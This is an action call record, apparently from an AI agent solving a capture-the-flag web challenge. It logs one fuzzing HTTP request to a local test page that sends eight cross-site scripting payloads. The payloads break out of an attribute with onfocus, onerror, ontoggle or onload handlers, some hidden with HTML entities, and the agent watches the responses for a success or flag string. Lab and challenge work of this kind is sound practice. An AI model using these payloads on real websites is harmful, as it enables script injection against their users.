# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量测试不同事件属性与实体形态，寻找触发 success_star 成功分支的 payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-body-size":1200,"max-requests":10,"query":{"name":"{{params(p)}}"},"regexp-match":"(?i)congrat|success_star|FLAG\\{","timeout":10,"url":"http://127.0.0.1:33076/page","variables":{"p":["x\" autofocus onfocus=alert\u0026#40;\u0026apos;XSS\u0026apos;\u0026#41; x=\"","x\" onfocus=alert\u0026#40;\u0026apos;XSS\u0026apos;\u0026#41; autofocus x=\"","x\" onerror=alert\u0026#40;\u0026apos;XSS\u0026apos;\u0026#41;","x\" onerror=alert\u0026#40;String.fromCharCode\u0026#40;88,83,83\u0026#41;\u0026#41; x=\"","x\" onerror=alert\u0026#40;1\u0026#41; x=\"","\"onerror=alert\u0026#40;\u0026apos;XSS\u0026apos;\u0026#41;\"","x\" ontoggle=alert\u0026#40;\u0026apos;XSS\u0026apos;\u0026#41; x=\"","x\" onload=alert\u0026#40;\u0026apos;XSS\u0026apos;\u0026#41; x=\""]}},"identifier":"success_payload_sweep"}
```

